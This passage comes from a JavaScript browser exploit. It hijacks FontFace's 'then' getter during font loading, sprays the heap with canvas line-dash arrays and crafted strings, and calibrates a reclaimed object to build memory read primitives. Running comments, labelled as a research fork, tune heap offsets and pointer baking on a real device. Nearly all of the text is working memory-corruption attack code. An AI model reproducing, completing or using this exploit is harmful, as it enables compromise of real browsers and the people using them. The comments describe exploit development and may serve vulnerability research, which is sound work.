    `independentContexts=${carrier_contexts.length}|pregrown=1|dash=10|headers=0,32|sets=3|getterPairs=1700|thenStages=12|postChecks=72|controls=ok`,
  );
  fail_after(120000);

  Object.defineProperty(FontFace.prototype, 'then', {
    configurable: true,
    get: function () {
      if (then_getter_fired || terminal) return undefined;
      then_getter_fired = true;
      const then_face = this;
      probe('T_GET', 'g=1');
      try {
        style_element.parentNode.removeChild(style_element);
      } catch (e) {
        verdict('STYLE_REMOVE_EXCEPTION|' + e.name, 'fail');
        return undefined;
      }
      try {
        document.body.offsetHeight;
      } catch (e2) {
        verdict('LAYOUT_EXCEPTION|' + e2.name, 'fail');
        return undefined;
      }
      for (let s = 0; s < FACE_CARRIER_COUNT; s++) make_face_carrier(s);

      for (let t = 0; t < STREAM_PAIR_COUNT; t++) {
        make_string(t);
        carrier_contexts[t].save();
        carrier_contexts[t].lineWidth = 2;
      }

      return function (resolve, reject) {
        if (then_job_executed || terminal) {
          try {
            if (typeof resolve === 'function') resolve(then_face);
          } catch (e3) {}
          return;
        }
        then_job_executed = true;
        beacon('T_JOB', 'job=1');
        flush_beacons();
        try {
          early_winner = find_winner();
          if (early_winner < 0) early_error = 'THENABLE_WINNER_MISS';
          else {
            winner_view = carrier_views[early_winner];
            early_real_table = read_qword(winner_view, TABLE_OFFSET);
            early_wrapper = read_qword(winner_view, WRAPPER_OFFSET);
            // Research fork 2026-12-06: widen the heap window 32MB→64MB.
            // Post-reboot the winner table lands near the old 0x1002000000
            // ceiling (0x1001a23800 observed) and TABLE_RANGE runs exceeded
            // it — the heap grew past the calibrated window.
            if (early_real_table < 0x1000000000 || early_real_table > 0x1004000000) early_error = 'THENABLE_TABLE_RANGE';
            else if (early_wrapper < 0x1000000000 || early_wrapper > 0x1004000000) early_error = 'THENABLE_WRAPPER_RANGE';
            else {
              const winner_delta = early_winner - WINNER_ANCHOR;
              const table_offset = early_real_table & 0x3fff;
              // Research fork 2026-12-06: nearest-integer (half-down) rounding.
              // The calibrated floor(x)*2 form yields EVEN shifts only, so plans
              // could never match odd measured indices. Clamp widened ±8→±96:
              // the heap lands tables at 0x2e0-0x3940 (shifts up to 85); the
              // linear formula is exact unclamped — winner=40 off=0x2e0
              // predicts 1510+85=1595 == measured 1595 exactly.
              const table_shift = Math.max(-96, Math.min(96, Math.ceil((0x3850 - table_offset) / 0x140 * 2 - 0.5)));
              // Research fork 2026-12-06: baseline is 1510 for NEAR-anchor
              // winners (|w-41|<=12; measured got=1510+shift, e.g. w=39-44)
              // and 1509 for FAR winners (w=14/17 measured 1509+shift). The
              // constant-1510 form left far winners at d=-1; the old full
              // winner_delta (=w-41) over-corrected (d=w-40). The distance-
              // gated ±1 fits every observed winner (near |Δ|≤6, far |Δ|≥24).
              const near_anchor = Math.abs(winner_delta) <= 12;
              early_string_index = EARLY_STRING_INDEX + (near_anchor ? 1 : 0) + table_shift;
              early_dash_index = EARLY_DASH_INDEX + (near_anchor ? 1 : 0) + table_shift;
              // Research fork 2026-12-07 (device): all three winner-41 runs of
              // the v2 batch sat on a rounding boundary of table_shift
              // ((0x3850 - tableOff) a multiple of 0xa0, not 0x140) and the
              // calibration measured ONE PAIR BELOW this formula. The baked
              // graphs cover "as predicted" (d=0) and "one above" (d=+1), so
              // for that winner predict one lower; a non-boundary winner-41
              // run then arrives at d=+1, which the aux graph covers.
              if (early_winner === 41) {
                early_string_index -= 1;
                early_dash_index -= 1;
              }
              const page0 = page_base_of(early_real_table) + 0x4000;
              // Research fork 2026-12-07: bake for the strings' REAL offset
              // (stage_bake_shift — measured on the device, see there). The
              // plans below therefore describe where the strings will be, so
              // the bounds check and every baked pointer are physical.
              const bake_k = stage_bake_shift(early_winner);
              const string_plan = shift_plan(make_phase_plan('string', page0, early_string_index), bake_k),
                dash_plan = shift_plan(make_phase_plan('dash', page0, early_dash_index), bake_k);
              const chunk = early_real_table - (early_real_table % CHUNK_SIZE);
              const string_last = string_plan.all_bases[11] + 80,
                dash_last = dash_plan.all_bases[11] + 80;
              // Research fork 2026-12-07: the bounds only matter for the
              // stage-string path (its reads go to the planned cells). Bake
              // anyway and let run_preplaced_graph decide: dash mode does not
              // need the strings' position, stage mode reports INCONCLUSIVE.
              early_bounds_fail =
                string_plan.alloc_base < chunk + PAGE_SIZE ||
                dash_plan.alloc_base < chunk + PAGE_SIZE ||
                string_last > chunk + CHUNK_SIZE ||
                dash_last > chunk + CHUNK_SIZE ||
                page_base_of(string_plan.alloc_base) !== page_base_of(string_plan.all_bases[11]) ||
                page_base_of(dash_plan.alloc_base) !== page_base_of(dash_plan.all_bases[11]);
              if (early_bounds_fail) beacon('STAGE_BOUNDS_FAIL', 's=0x' + hex64(string_plan.alloc_base) + '|d=0x' + hex64(dash_plan.alloc_base));
              {
                // Research fork 2026-12-07: WHY THE WEAKPTR GATE FIRED. The
                // stage strings bake ABSOLUTE pointers from the EARLY plan
                // (index early_string/dash_index), but the calibration later
                // measures the true pair index, and run_calibration's ±1
                // tolerance lets a run proceed when they differ. Each index
                // step is 160 bytes (2 cells), so with d = measured − early
                // ≠ 0 every string→string link lands 2·d cells off:
                //   A1 → the SV2 cell (a V node read as a property entry,
                //        id 0x100 ≠ 0x74 font-display) ⇒ getPropertyValue
                //        finds nothing ⇒ FontFace::display() ⇒ "auto".
                // Log evidence (whole host.log): successes are 7/7 at d=0,
                // WEAKPTR_SHAPE_FIRST is 20/20 at d≠0 (15× d=+1, 5× adopted
                // with effective +2). Page0-relative targets (the dash-array
                // B node) never drift — only string-internal links do.
                //
                // Fix: keep the primary (shift-0) nodes byte-identical, and
                // add a second-slot aux graph for the observed +1 shift.
                // Landing rule: a link baked as "payload of cell t" (early
                // frame) is the payload of PHYSICAL cell t+2d. With d=+1 the
                // string branch uses cells 6..11's free second slots:
                //   A1aux(cell6+16) → t=7 ⇒ cell9+16 = C1aux → t=1 ⇒ cell3
                //   A2aux(cell7+16) → t=8 ⇒ cell10+16 = C2aux → t=−2 ⇒ cell0
                // (cell 3 / cell 0 are the proven V2 / V1 nodes → B). The
                // dash branch mirrors it on cells 0..5 (→ V2'/V1' = 9 / 6).
                // Every node uses an encoding already proven on this device.
                // Cell payloads from the plan base (valid for ANY integer
                // cell index — all_bases[] only holds 0..11):
                //   payload(cell t, slot s) = alloc_base + 80·t + 20 + 16·s
                // Plain arithmetic, no helper closures: everything allocated
                // between the spray and these strings moves them (that is
                // what the marker validation measures), so the baking step
                // stays allocation-neutral. Values identical to
                // payload(cell t, slot s) = alloc_base + 80·t + 20 + 16·s.
                const S7s1 = string_plan.all_bases[7] + 36,
                  S8s1 = string_plan.all_bases[8] + 36,
                  S1s0 = string_plan.all_bases[1] + 20,
                  Sm2s0 = string_plan.alloc_base - 2 * 80 + 20;
                const D1s1 = dash_plan.all_bases[1] + 36,
                  D2s1 = dash_plan.all_bases[2] + 36,
                  D7s0 = dash_plan.all_bases[7] + 20,
                  D4s0 = dash_plan.all_bases[4] + 20;
                const cell0 = slot1_a_chars(graph_v_chars(string_plan.packed_source - 4, 0), D1s1);
                const cell1 = slot1_a_chars(graph_c_chars(string_plan.payloads[0], 1), D2s1);
                const cell2 = graph_a_chars(string_plan.payloads[1], 2);
                const cell3 = slot1_c_chars(graph_v_chars(string_plan.packed_source - 4, 3), D7s0);
                const cell4 = slot1_c_chars(graph_c_chars(string_plan.payloads[3], 4), D4s0);
                const cell5 = graph_a_chars(string_plan.payloads[4], 5);
                const cell6 = slot1_a_chars(graph_v_chars(dash_plan.packed_source - 4, 6), S7s1);
                const cell7 = slot1_a_chars(graph_c_chars(dash_plan.payloads[0], 7), S8s1);
                const cell8 = graph_a_chars(dash_plan.payloads[1], 8);
                const cell9 = slot1_c_chars(graph_v_chars(dash_plan.packed_source - 4, 9), S1s0);
                const cell10 = slot1_c_chars(graph_c_chars(dash_plan.payloads[3], 10), Sm2s0);
                const cell11 = graph_a_chars(dash_plan.payloads[4], 11);
                const chars = [
                  cell0,
                  cell1,
                  cell2,
                  cell3,
                  cell4,
                  cell5,
                  cell6,
                  cell7,
                  cell8,
                  cell9,
                  cell10,
                  cell11,
                ];
                const stage_sv1 = String.fromCharCode.apply(null, chars[0]);
                const stage_sc1 = String.fromCharCode.apply(null, chars[1]);
                const stage_sa1 = String.fromCharCode.apply(null, chars[2]);
                const stage_sv2 = String.fromCharCode.apply(null, chars[3]);
                const stage_sc2 = String.fromCharCode.apply(null, chars[4]);
                const stage_sa2 = String.fromCharCode.apply(null, chars[5]);
                const stage_dv1 = String.fromCharCode.apply(null, chars[6]);
                const stage_dc1 = String.fromCharCode.apply(null, chars[7]);
                const stage_da1 = String.fromCharCode.apply(null, chars[8]);
                const stage_dv2 = String.fromCharCode.apply(null, chars[9]);
                const stage_dc2 = String.fromCharCode.apply(null, chars[10]);
                const stage_da2 = String.fromCharCode.apply(null, chars[11]);
                stage_strings = [
                  stage_sv1,
                  stage_sc1,
                  stage_sa1,
                  stage_sv2,
                  stage_sc2,
                  stage_sa2,
                  stage_dv1,
                  stage_dc1,
                  stage_da1,
                  stage_dv2,
                  stage_dc2,
                  stage_da2,
                ];
                let content_ok = stage_strings.length === 12;
                for (let si = 0; content_ok && si < 12; si++) content_ok = bytes_equal(string_bytes(stage_strings[si]), chars[si]);
                if (!content_ok) early_error = 'THENABLE_STAGE_CONTENT';
                else {
                  string_plan.winner = dash_plan.winner = early_winner;
                  string_plan.victim_table = dash_plan.victim_table = early_real_table;
                  string_plan.wrapper = dash_plan.wrapper = early_wrapper;
                  string_plan.all_chars = dash_plan.all_chars = chars;
                  early_plans = { string: string_plan, dash: dash_plan };
                }
              }
            }
          }
        } catch (e4) {
          early_error = 'THENABLE_JOB_' + e4.name;
        }
        if (!early_error && !terminal)
          beacon(
            'MIX_DONE',
            `strings=${spray_strings.length}|copies=${STREAM_PAIR_COUNT}|order=S,D|thenJob=1|stages=12|stringBase=0x${hex64(early_plans.string.alloc_base)}|dashBase=0x${hex64(early_plans.dash.alloc_base)}|bakeK=${early_plans.string.cell_shift || 0}`,
          );
        try {
          if (typeof resolve === 'function') resolve(then_face);
          else early_error = early_error || 'THENABLE_NO_RESOLVE';
        } catch (e5) {
          early_error = early_error || 'THENABLE_RESOLVE_' + e5.name;
        }
      };
    },
  });

  return true;
}

//#endregion

//#region Calibration
function controls_valid() {
  for (let i = 0; i < control_views.length; i++) {
    const v = control_views[i];
    if (
      has_non_zero(v, TABLE_OFFSET) ||
      has_non_zero(v, WRAPPER_OFFSET) ||
      read_uint32(v, OP_COUNT_OFFSET) !== 0 ||
      read_uint32(v, MAX_OP_OFFSET) !== 512 ||
      v[STATUS_OFFSET] !== 3
    )
      return false;
  }
  return true;
}

function disarm_face() {
  if (!winner_view) return;
  put64(winner_view, SOURCE_POINTER_OFFSET, 0);
  put32(winner_view, SOURCE_CAPACITY_OFFSET, 0);
  put32(winner_view, SOURCE_SIZE_OFFSET, 0);
  put64(winner_view, TABLE_OFFSET, 0);
  put32(winner_view, OP_COUNT_OFFSET, 0);
  put32(winner_view, MAX_OP_OFFSET, 512);
  winner_view[LOAD_BEHAVIOR_OFFSET] = 0;
  winner_view[STATUS_OFFSET] = 4;
  winner_view[OVERRIDE_OFFSET] = 0;
}
function prepare_face(t) {
  disarm_face();
  if (!winner_view) return;
  put64(winner_view, TABLE_OFFSET, t);
}
function add_with(set_index, tag, t) {
  beacon(tag + '_ENTER', 'set=' + set_index + '|table=0x' + hex64(t));
  prepare_face(t);
  const op_before = read_uint32(winner_view, OP_COUNT_OFFSET);
  let err = null;
  let table_now = '';
  let op = 0;
  if (op_before !== 0) {
    verdict(tag + '_OP_PRE_NOT_ZERO|op=' + op_before, 'fail');
    return false;
  }
  try {
    font_sets[set_index].add(target);
  } catch (e) {
    err = e;
  }
  try {
    table_now = hex_qword(winner_view, TABLE_OFFSET);
    op = read_uint32(winner_view, OP_COUNT_OFFSET);
  } catch (e2) {
    err = err || e2;
  }
  disarm_face();
  beacon(tag + '_EXIT', 'tableNow=' + table_now + '|opBefore=' + op_before + '|opAfter=' + op + '|disarmed=1');
  if (err) {
    verdict(tag + '_EXCEPTION|' + err.name, 'fail');
    return false;
  }
  if (table_now !== '0x' + hex64(t)) {
    verdict(tag + '_TABLE_REPLACED|now=' + table_now, 'fail');
    return false;
  }
  if (op !== 1) {
    verdict(tag + '_OP_NOT_ONE|op=' + op, 'fail');
    return false;
  }
  if (!controls_valid()) {
    verdict('INVALID_CONTROL_POST_' + tag, 'fail');
    return false;
  }
  return true;
}

function scan_contexts(tag, mode) {
  const hits = [];
  const unexpected = [];
  let baseline = 0;
  let scanned = 0;
  for (let idx = 0; idx < carrier_contexts.length; idx++) {
    let a;
    try {
      a = carrier_contexts[idx].getLineDash();
    } catch (e) {
      unexpected.push(idx + ':exception-' + e.name);
      break;
    }
    scanned++;
    if (!a || a.length !== 10) {
      unexpected.push(idx + ':len-' + (a ? a.length : 'null'));
      break;
    }
    const bb = [];
    for (let bi = 0; bi < 10; bi++) bb.push(float64_bits(a[bi]));
    const fixed =
      bits_match(bb[1], BASE1_LOW, BASE1_HIGH) &&
      bits_match(bb[3], 0, 0) &&
      bits_match(bb[5], BASE1_LOW, BASE1_HIGH) &&
      bits_match(bb[7], 0, 0) &&
      bits_match(bb[8], 0, 0) &&
      bits_match(bb[9], 0, 0);
    const second_hit =
      fixed && bits_match(bb[0], BASE0_LOW, BASE0_HIGH) && bits_match(bb[2], 0, 0) && bits_match(bb[4], HIT0_LOW, HIT0_HIGH) && bucket_ok(bb[6]);
    const base =
      fixed &&
      bits_match(bb[0], BASE0_LOW, BASE0_HIGH) &&
      bits_match(bb[2], 0, 0) &&
      bits_match(bb[4], BASE0_LOW, BASE0_HIGH) &&
      bits_match(bb[6], 0, 0);
    if (base) baseline++;
    else if (mode === 'second' && second_hit) hits.push(idx);
    else if (unexpected.length < 6)
      unexpected.push(
        idx +
          ':q0=' +
          hex32(bb[0].hi) +
          hex32(bb[0].lo) +
          ':q1=' +
          hex32(bb[1].hi) +
          hex32(bb[1].lo) +
          ':q4=' +
          hex32(bb[4].hi) +
          hex32(bb[4].lo) +
          ':q5=' +
          hex32(bb[5].hi) +
          hex32(bb[5].lo),
      );
  }
  beacon('CTX_SCAN', `tag=${tag}|mode=${mode}|hits=${hits.join(',')}|baseline=${baseline}|scanned=${scanned}|unexpected=${unexpected.join(',')}`);
  return {
    clean: unexpected.length === 0 && scanned === carrier_contexts.length,
    hits: hits,
    unexpected: unexpected,
    baseline: baseline,
  };
}
function pristine_strings(tag) {
  const snap = snapshot_strings(),
    hits = find_string_ptr(),
    sv = strings_valid();
  let header = true;
  for (let i = 0; i < spray_strings.length; i++) {
    const s = spray_strings[i];
    if (
      read_u32_string(s, HASH_TABLE_OFFSET - 16) !== 0 ||
      read_u32_string(s, HASH_TABLE_OFFSET - 12) !== 0 ||
      read_u32_string(s, HASH_TABLE_OFFSET - 8) !== 0 ||
      read_u32_string(s, HASH_TABLE_OFFSET - 4) !== HASH_TABLE_SIZE
    ) {
      header = false;
      break;
    }
    for (let j = 0; j < 8; j++)
      if (s.charCodeAt(HASH_TABLE_OFFSET + j) !== 0) {
        header = false;
        break;
      }
    if (!header) break;
  }
  beacon('STRING_PRE', 'tag=' + tag + '|hits=' + hits.length + '|valid=' + (sv.ok ? 1 : 0) + '|header=' + (header ? 1 : 0));
  return { ok: hits.length === 0 && sv.ok && header, hits: hits, header: header, snap: snap };
}
function read_u32_string(s, o) {
  return (s.charCodeAt(o) | (s.charCodeAt(o + 1) << 8) | (s.charCodeAt(o + 2) << 16) | (s.charCodeAt(o + 3) << 24)) >>> 0;
}

function dash_words(index) {
  const a = carrier_contexts[index].getLineDash(),
    out = [];
  if (!a || a.length !== 10) return null;
  for (let i = 0; i < 10; i++) out.push(float64_bits(a[i]));
  return out;
}
function exact_baseline(words) {
  if (!words || words.length !== 10) return false;
  return (
    bits_match(words[0], BASE0_LOW, BASE0_HIGH) &&
    bits_match(words[1], BASE1_LOW, BASE1_HIGH) &&
    bits_match(words[2], 0, 0) &&
    bits_match(words[3], 0, 0) &&
    bits_match(words[4], BASE0_LOW, BASE0_HIGH) &&
    bits_match(words[5], BASE1_LOW, BASE1_HIGH) &&
    bits_match(words[6], 0, 0) &&
    bits_match(words[7], 0, 0) &&
    bits_match(words[8], 0, 0) &&
    bits_match(words[9], 0, 0)
  );
}
function drop_calibration_client() {
  let had = false,
    removed = false,
    still = true,
    err = null;
  try {
    had = font_sets[0].has(target) === true;
    removed = font_sets[0].delete(target) === true;
    still = font_sets[0].has(target) === true;
  } catch (e) {
    err = e;
  }
  disarm_face();
  beacon('CAL_DROP', 'had=' + (had ? 1 : 0) + '|removed=' + (removed ? 1 : 0) + '|still=' + (still ? 1 : 0) + '|disarmed=1');
  if (err) {
    verdict('CAL_DROP_EXCEPTION|' + err.name, 'fail');
    return false;
  }
  if (!had || !removed || still) {
    verdict('CAL_DROP_FAILED|had=' + (had ? 1 : 0) + '|removed=' + (removed ? 1 : 0) + '|still=' + (still ? 1 : 0), 'fail');
    return false;
  }
  if (!controls_valid()) {
    verdict('INVALID_CONTROL_POST_CAL_DROP', 'fail');
    return false;
  }
  return true;
}

function run_calibration() {
  if (terminal) return;
  if (!controls_valid()) {
    verdict('INVALID_CONTROL_PRE_CAL', 'fail');
    return;
  }
  const pre_strings = pristine_strings('CAL');
  if (pre_strings.hits.length) {
    verdict('INVALID_PREEXISTING_STRING|hits=' + pre_strings.hits.length, 'fail');
    return;
  }
  if (!pre_strings.header) {
    verdict('INVALID_TABLE_HEADER', 'fail');
    return;
  }
  if (!pre_strings.ok) {
    verdict('INVALID_PRECONTROL_STRING', 'fail');
    return;
  }
  const pre_contexts = scan_contexts('CAL_PRE', 'baseline');
  if (!pre_contexts.clean || pre_contexts.baseline !== STREAM_PAIR_COUNT) {
    verdict(
      'INVALID_PREEXISTING_CARRIER|baseline=' +
        pre_contexts.baseline +
        '|unexpected=' +
        pre_contexts.unexpected.length,
      'fail',
    );
    return;
  }
  const page0 = page_base_of(victim_table) + 0x4000,
    slot0 = page0 + 0xa0,
    T0 = slot0 + 0x30;
  const real_chunk = victim_table - (victim_table % CHUNK_SIZE);
  // Research fork 2026-12-06: >= → > . The early STAGE_BOUNDS check already
  // guarantees the planned string/dash cells fit within the chunk; this scan
  // gate was redundant-strict at exact equality (page0 == chunk_end fired
  // CHUNK_BOUNDARY even though the cells fit — victimTable=0x1002efe860,
  // page0=0x1002f00000 == chunk_end).
  if (page0 > real_chunk + CHUNK_SIZE) {
    verdict('INCONCLUSIVE_CAL_TARGET_CHUNK_BOUNDARY|victimTable=0x' + hex64(victim_table) + '|page0=0x' + hex64(page0), 'fail');
    return;
  }
  beacon('CAL_TARGET', 'page0=0x' + hex64(page0) + '|slot=0|table=0x' + hex64(T0));
  if (!add_with(0, 'CAL_ADD', T0)) return;
  const post_strings = snapshot_strings(),
    sd = string_delta(pre_strings.snap, post_strings),
    sh = sd.hits;
  beacon('STRING_SCAN', 'hits=' + sh.length + (sh.length ? '|idx=' + sh[0].idx + '|off=' + sh[0].off + '|val=' + sh[0].val : ''));
  if (!sd.ok) {
    verdict('STRING_DELTA_INVALID|why=' + sd.why + '|hits=' + sh.length, 'fail');
    return;
  }
  if (!drop_calibration_client()) return;

  const direct = scan_contexts('CAL_POST', 'second');
  let branch = '';
  let idx = -1;
  let plan = null;
  let derived = null;
  if (!direct.clean) {
    verdict('INVALID_CARRIER_MUTATION|unexpected=' + direct.unexpected.length, 'fail');
    return;
  }
  if (sh.length === 1 && direct.hits.length === 0 && direct.baseline === STREAM_PAIR_COUNT) {
    branch = 'string';
    idx = sh[0].idx;
    // Research fork 2026-12-06: ±1 tolerance — the index sits on the shift
    // formula's rounding boundary (observed d=±1 both directions). The
    // measured idx is truth; the plan below re-derives from it.
    if (Math.abs(idx - early_string_index) > 1) {
      verdict('INCONCLUSIVE_CAL_INDEX_DRIFT|got=' + idx + '|want=' + early_string_index, 'fail');
      return;
    }
    const measured = T0 - 20 - sh[0].off;
    if (measured !== slot0) {
      verdict('CAL_GEOMETRY_MISMATCH|base=0x' + hex64(measured) + '|slot0=0x' + hex64(slot0), 'fail');
      return;
    }
  } else if (sh.length === 0 && direct.hits.length === 1 && direct.baseline === STREAM_PAIR_COUNT - 1) {
    branch = 'dash';
    idx = direct.hits[0];
    // Research fork: ±1 tolerance (see string branch above).
    if (Math.abs(idx - early_dash_index) > 1) {
      verdict('INCONCLUSIVE_DIRECT_DASH_INDEX_DRIFT|got=' + idx + '|want=' + early_dash_index, 'fail');
      return;
    }
  } else if (sh.length === 0 && direct.hits.length === 0 && direct.baseline === STREAM_PAIR_COUNT) {
    verdict('INCONCLUSIVE_PAGE_RELATION|branch=next|stringHits=0|dashHits=0', 'fail');
    return;
  } else {
    verdict('INVALID_PHASE_TRANSITION|stringHits=' + sh.length + '|dashHits=' + direct.hits.length + '|baseline=' + direct.baseline, 'fail');
    return;
  }

  if (!early_plans || !early_plans[branch]) {
    verdict('INCONCLUSIVE_NO_EARLY_PLAN', 'fail');
    return;
  }
  // Research fork 2026-12-06: with ±1 index tolerance the early plan (want)
  // and derived plan (measured idx) differ by one cell — same_phase_plan
  // would reject. Operate on the DERIVED (measured) plan (truth); keep the
  // winner/victim/wrapper identity checks against the early plan.
  const ep = early_plans[branch];
  derived = make_phase_plan(branch, page0, idx);
  // make_phase_plan leaves winner/victim_table/wrapper/all_chars as
  // placeholders (-1/0/0/null); the early phase (arw.js:771-774) fills the
  // real values. Copy them onto the derived plan so downstream reads real
  // data (plan.all_chars.length, SPLIT_TARGET, run_preplaced_graph) while
  // the index-dependent cells stay at the measured idx.
  derived.winner = ep.winner;
  derived.victim_table = ep.victim_table;
  derived.wrapper = ep.wrapper;
  derived.all_chars = ep.all_chars;
  plan = derived;
  if (
    ep.winner !== early_winner ||
    ep.victim_table !== early_real_table ||
    ep.wrapper !== early_wrapper
  ) {
    verdict('EARLY_PLAN_GEOMETRY_DRIFT|branch=' + branch, 'fail');
    return;
  }
  beacon(
    'SPLIT_TARGET',
    `branch=${branch}|calIndex=${idx}|chunk=0x${hex64(victim_table - (victim_table % CHUNK_SIZE))}|packedProperties=0x${hex64(plan.packed_properties)}|packedSource=0x${hex64(plan.packed_source)}|allocBase=0x${hex64(plan.alloc_base)}|graphBase=0x${hex64(plan.bases[0])}|postChecks=72`,
  );
  run_preplaced_graph(idx, plan);
}

function find_winner() {
  // Research fork 2026-12-06: prefer the VALID carrier closest to
  // WINNER_ANCHOR. Post-reboot the heap is volatile — first-valid scanned
  // winners 12-57 (winner_delta -29..+16), breaking the index math and
  // landing tables in far buckets (0x470-0x3800) the shift formula can't
  // predict. Anchor preference pins winner≈40 → bucket≈0x3800 → plan 1510.
  let best = -1;
  let best_dist = Infinity;
  for (let i = 0; i < carrier_fill; i++) {
    const v = carrier_views[i];
    if (!ptr_at(v, WRAPPER_OFFSET) || !has_non_zero(v, TABLE_OFFSET)) continue;
    const t = read_qword(v, TABLE_OFFSET);
    if (t < 0x1000000000 || t > 0x1004000000) continue;
    const d = Math.abs(i - WINNER_ANCHOR);
    if (d < best_dist) { best_dist = d; best = i; }
  }
  return best;
}
function target_from(fs) {
  if (!fs) return null;
  for (let i = 0; i < fs.length; i++) if (fs[i] && fs[i] !== probe_face) return fs[i];
  return null;
}

function scan() {
  if (scan_started || terminal) return;
  scan_started = true;
  beacon(
    'SCAN_ENTER',
    `resolved=${resolved}|then=${then_getter_fired}|thenJob=${then_job_executed}|faceSpray=${carrier_fill}|strings=${spray_strings.length}|copies=${STREAM_PAIR_COUNT}|stages=${stage_strings.length}`,
  );
  if (early_error) {
    verdict('INCONCLUSIVE_' + early_error, 'fail');
    return;
  }
  if (!early_plans || !then_job_executed) {
    verdict('INCONCLUSIVE_NO_EARLY_PLAN', 'fail');
    return;
  }
  winner = find_winner();
  if (winner < 0) {
    verdict('INCONCLUSIVE_FACE_RECLAIM_MISS', 'fail');
    return;
  }
  winner_view = carrier_views[winner];
  target = target_from(loaded_faces);
  if (!target) {
    verdict('NO_TARGET|winner=' + winner, 'fail');
    return;
  }
  victim_table = read_qword(winner_view, TABLE_OFFSET);
  const wrap = read_qword(winner_view, WRAPPER_OFFSET);
  // Research fork 2026-12-06: match the widened 64MB heap window (early
  // check ~line 677) and beacon the offending value — winner=12 is likely a
  // late-filling false winner (find_winner returns the FIRST carrier with a
  // wrapper + non-zero table); legit winners have been idx=40.
  if (victim_table < 0x1000000000 || victim_table > 0x1004000000) {
    beacon('BAD_TABLE_DBG', 'victim=0x' + hex64(victim_table) + '|winner=' + winner);
    verdict('BAD_REAL_TABLE|winner=' + winner, 'fail');
    return;
  }
  if ((victim_table - 0x10) % 16 !== 0) {
    verdict('BAD_TABLE_ALIGN16|table=0x' + hex64(victim_table), 'fail');
    return;
  }
  if (
    winner !== early_winner ||
    victim_table !== early_real_table ||
    wrap !== early_wrapper ||
    early_plans.string.winner !== winner ||
    early_plans.dash.winner !== winner ||
    early_plans.string.victim_table !== victim_table ||
    early_plans.dash.victim_table !== victim_table ||
    early_plans.string.wrapper !== wrap ||
    early_plans.dash.wrapper !== wrap
  ) {
    verdict('EARLY_IDENTITY_DRIFT|early=' + early_winner + '|late=' + winner, 'fail');
    return;
  }
  beacon(
    'WINNER',
    'idx=' +
      winner +
      '|table=0x' +
      hex64(victim_table) +
      '|wrapper=' +
      hex_qword(winner_view, WRAPPER_OFFSET) +
      '|tableOff=0x' +
      hex64(victim_table & 0x3fff) +
      '|stringIdx=' +
      early_string_index +
      '|dashIdx=' +
      early_dash_index,
  );
  setTimeout(run_calibration, 25);
}

//#endregion

//#region Packed graph
function run_preplaced_graph(idx, plan) {
  flush_beacons();
  if (idx < 0 || idx + 5 >= STREAM_PAIR_COUNT) {
    verdict('INCONCLUSIVE_SPLIT_BOUNDARY|idx=' + idx, 'fail');
    return;
  }
  if (!exact_baseline(dash_words(idx + 4)) || !exact_baseline(dash_words(idx + 5))) {
    verdict('INVALID_SPLIT_BASELINE|idx=' + idx, 'fail');
    return;
  }
  const properties_context = carrier_contexts[idx + 4];
  const source_context = carrier_contexts[idx + 5];
  const carrier_snapshot = snapshot_carrier();

  const packed_properties = plan.packed_properties;
  const packed_source = plan.packed_source;
  const read_target_1 = plan.wrapper;
  let read_target_2 = 0;
  let read_target_3 = 0;
  const loc = [];
  const family_name = 'p1242e_' + hex32(KEY_NONCE) + '_' + idx;
  let font_css = '';
  const queries = [];
  const before = [];
  let source_host_before = null;

  let decoded_1 = null;
  let decoded_2 = null;
  let decoded_3 = null;
  let weak_ref = 0;
  let weak_face = 0;
  let backing = 0;
  let loaded_promise = 0;

  let marker_expected = null;
  let marker_after = null;
  let packed_snapshot = null;
  let packed_before = null;
  let packed_after = null;
  let packed_restored = false;

  let add_attempted = false;
  let registered = false;
  let detached = false;
  let display_1 = false;
  let display_2 = false;
  let v_cached_1 = false;
  let v_cached_2 = false;
  let v_cached_3 = false;
  let err = null;
  let cleanup_error = null;
  let cleanup_safe = false;
  let cleanup_carrier = false;
  let cleanup_base4 = false;
  let cleanup_base5 = false;
  let cleanup_source = false;
  let cleanup_marker = false;

  // Research fork 2026-12-07: bootstrap-graph selection (the stage strings
  // are baked in the then-job — see the "WHY THE WEAKPTR GATE FIRED" comment
  // there) and the phase clock. Defaults = the original shift-0 path.
  let aux_path = false;
  let d_eff = 0;
  let a_first = 0;
  let a_second = 0;
  let decode1_v = plan.graph_skip;
  let decode2_v = plan.graph_skip + 3;
  const t_enter = now_ms();

  // Research fork 2026-12-07: 'dash' = page-relative graph (see
  // dash_graph_words), 'stage' = the stage-string graphs. Dash mode needs the
  // subnormal probe to round-trip and both packed buffers to be proven at
  // their modelled addresses.
  let graph_mode = 'stage';
  let sub_ok = false;
  let addr_p = false;
  let addr_s = false;
  let marker_state = 'n/a';
  let scan_k = null;
  let scan_mask = 0;
  let scan_partial = '';
  let dash_graph = null;
  let mem_sub = false;
  let mem_sub5 = false;
  let dash_ok = false;

  // Research fork 2026-12-07: the stage strings were BAKED for the offset
  // stage_bake_shift(early_winner) (see the then-job), so start from that
  // position; the cell scan below measures any remaining offset (k_rel).
  const bake_k = stage_bake_shift(early_winner);
  plan = shift_plan(plan, bake_k);
  // Research fork 2026-12-07: where does this device zero SUBNORMAL doubles?
  // v2 showed getLineDash returning 0 for them (DASH_PROBE sub=0). Three
  // possible places, only one of which leaves the dash-array graph usable:
  //   js  — the JS engine itself (float64_from_bits → float64_bits)
  //   mem — on the way into the canvas
  //   rb  — only on read-back (js=1, mem=1): memory intact, graph usable
  let jssub = false;
  try {
    jssub = bits_match(float64_bits(float64_from_bits(0x74, 0x78)), 0x74, 0x78);
  } catch (e) {
    jssub = false;
  }

  for (let li = 0; li < 6; li++) loc[li] = { payload: plan.payloads[li] };
  for (let qi = 0; qi < 12; qi++)
    queries[qi] = {
      one: { hit: scalar_string(STAGE_MARKERS[qi]), lo: scalar_string(STAGE_MARKERS[qi] - 1), hi: scalar_string(STAGE_MARKERS[qi] + 1) },
      two: { hit: scalar_string(STAGE_MARKERS_2[qi]), lo: scalar_string(STAGE_MARKERS_2[qi] - 1), hi: scalar_string(STAGE_MARKERS_2[qi] + 1) },
    };
  try {
    if (stage_strings.length !== 12 || plan.all_chars.length !== 12) throw new Error('STAGE_COUNT');
    for (let bi = 0; bi < 12; bi++) {
      before[bi] = string_bytes(stage_strings[bi]);
      if (!bytes_equal(before[bi], plan.all_chars[bi])) throw new Error('STAGE_' + STAGE_NAMES[bi] + '_CONTENT_PRE');
    }
    source_host_before = string_bytes(spray_strings[idx + 5]);
    if (source_host_before[56] !== 2 || source_host_before[57] !== 0 || source_host_before[58] !== 0 || source_host_before[59] !== 0)
